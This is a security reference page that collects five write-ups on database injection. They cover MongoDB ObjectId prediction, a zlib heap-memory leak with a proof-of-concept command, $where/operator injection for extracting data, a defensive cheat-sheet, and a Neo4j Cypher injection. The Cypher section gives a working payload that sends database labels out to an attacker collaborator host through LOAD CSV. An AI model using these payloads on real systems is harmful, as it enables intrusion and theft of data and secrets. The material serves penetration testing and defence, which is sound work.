# NoSQL Injection — Techniques

5 step-by-step write-ups.

## Mongo Objectid Predict

**Target:** N/A (reference: HACKTRICKS)

Example [from here](https://techkranti.com/idor-through-mongodb-object-ids-prediction/).

MongoDB ObjectIds are **12-byte values**, conventionally displayed as 24 hexadecimal characters:

For example, here’s how we can dissect an actual Object ID returned by an application: 5f2459ac9fa6dc2500314019

1. `5f2459ac`: a 4-byte Unix timestamp (`1596217772`, Friday, 31 July 2020 17:49:32 UTC)
2. `9fa6dc2500`: a 5-byte random value generated once per client-side process
3. `314019`: a 3-byte counter initialized to a random value

Older ObjectId layouts exposed separate machine and process identifiers; the current specification replaced those fields with one per-process random value. The timestamp changes once per second and the counter increments within a process, so IDs observed from the same generator in a narrow time window can still be partially predictable. This is not universal: drivers generate ObjectIds client-side, different processes use different random values, and applications may choose unrelated `_id` values.

Given an observed ObjectId, `mongo-objectid-predict` generates nearby candidates for authorization testing. Treat this as a targeted IDOR test rather than a general ObjectId breaker: it is most effective when the target IDs share the timestamp, process-random component, and adjacent counter values.

The upstream command exposes `--counter-diff` (how many adjacent counter values to explore), `--per-counter` (how many timestamp offsets to try for each counter), and `--backward` (generate earlier rather than later candidates). Its defaults are `20` and `60`, producing roughly a thousand candidates; expand them only after establishing that a smaller authorized sample shares the generator component.

```bash
./mongo-objectid-predict 5ae9b90a2c144b9def01ec37
./mongo-objectid-predict 5ae9b90a2c144b9def01ec37 --counter-diff 50 --per-counter 120
./mongo-objectid-predict 5ae9b90a2c144b9def01ec37 --backward
```

The repository currently contains Python 2-era code and describes the older machine-ID/process-ID terminology. Review or port it before use, and do not mistake generated candidates for evidence that a resource exists or that access is authorized.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Exploitation & harvesting workflow

**Target:** N/A (reference: HACKTRICKS)

1. Initiate the wire-protocol handshake advertising `compressors:["zlib"]` so the session uses zlib.
2. Send `OP_COMPRESSED` frames whose declared `uncompressedSize` is far larger than the real decompressed payload to force **oversized heap allocation full of old data**.
3. Craft the embedded BSON **without a final `\x00`** so the parser walks past attacker-controlled data into the oversized buffer while looking for a terminator.
4. MongoDB emits an error that includes the original message plus whatever heap bytes were scanned, leaking memory. Repeat with varying lengths/offsets to aggregate secrets (creds/API keys/session tokens), WiredTiger stats, and `/proc` artifacts.

The public PoC automates the probing offsets and carving of the returned fragments:

```bash
python3 mongobleed.py --host <target> --max-offset 50000 --output leaks.bin
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## NoSQL Injection — MongoDB

**Target:** N/A (reference: personal security KB)

1. Identify input vectors: URL params, JSON body fields, form fields
2. Probe for syntax injection: append ' to value — if 500/error with JSInterpreterFailure, $where-style JS injection is active
3. Probe for operator injection: replace string values with {"$ne":""} in JSON body — observe response change
4. Establish boolean oracle: find two distinct responses (e.g., 'Account locked' vs 'Invalid username', or user data vs error)
5. For data extraction: use char-by-char boolean with this.field[pos]=='char' (syntax injection) or this.field.match('^.{pos}char.*') (operator $where)
6. For field name discovery: use Object.keys(this)[N].match('^.{pos}char.*') with $where
7. For token endpoints: verify field name against GET endpoint with fieldname=invalid — look for 'Invalid token' response
8. Automate extraction with parallel batch requests for speed

Root cause: N/A (reference technique, no target context)

---

## Defensive Cheat-Sheet (updated 2025)

**Target:** N/A (reference: personal KB)

1. Strip or reject keys that start with `$`; if Express is in front of Mongo/Mongoose, sanitize `req.body`, `req.query`, and `req.params` before they reach the ORM.
2. Disable server-side JavaScript on self-hosted MongoDB (`--noscripting` or `security.javascriptEnabled: false`) so `$where` and similar JS sinks are unavailable.
3. Prefer `$expr` and typed query builders instead of `$where`.
4. Validate data types early (Joi/Ajv/Zod) and disallow arrays or objects where scalars are expected to avoid `[$ne]` tricks.
5. For GraphQL, translate filter arguments through an allow-list; never spread untrusted objects into Mongo/Mongoose filters.

Root cause: N/A (reference technique, no target context)

---

## Cypher injection in a Neo4j search: exfiltrating labels through LOAD CSV

**Target:** Private HackerOne program (Neo4j-backed organisation search)

**Severity/Bounty:** Not stated

1. In a rarely-used organisation search, append a single quote to the search term; the server returns a Neo4j/Cypher error instead of a normal result.
2. Learn Cypher's shape (MATCH/RETURN, list syntax) and note the query builds a list of filtered organisations.
3. Break out of the existing list expression and append new clauses. Working payload: `.*' | o ] AS filteredOrganisations CALL db.labels() YIELD label LOAD CSV FROM 'http://<collaborator>/' + label AS r //`.
4. `CALL db.labels()` yields every label in the database; `LOAD CSV FROM` makes the server issue an outbound request per label to your collaborator, leaking them one at a time; `//` comments out the rest of the original query.
5. Confirm the collaborator hits, then adapt the same pattern to exfiltrate property values (e.g. `MATCH (n) ... LOAD CSV FROM 'http://.../' + n.name`).
Root cause: User input is concatenated into a Cypher query, and Neo4j's `LOAD CSV`/`CALL` clauses let the injection make outbound requests that leak database contents.

> Source: https://marvelmaniac.medium.com/the-most-underrated-injection-of-all-time-cypher-injection-fa2018ba0de8
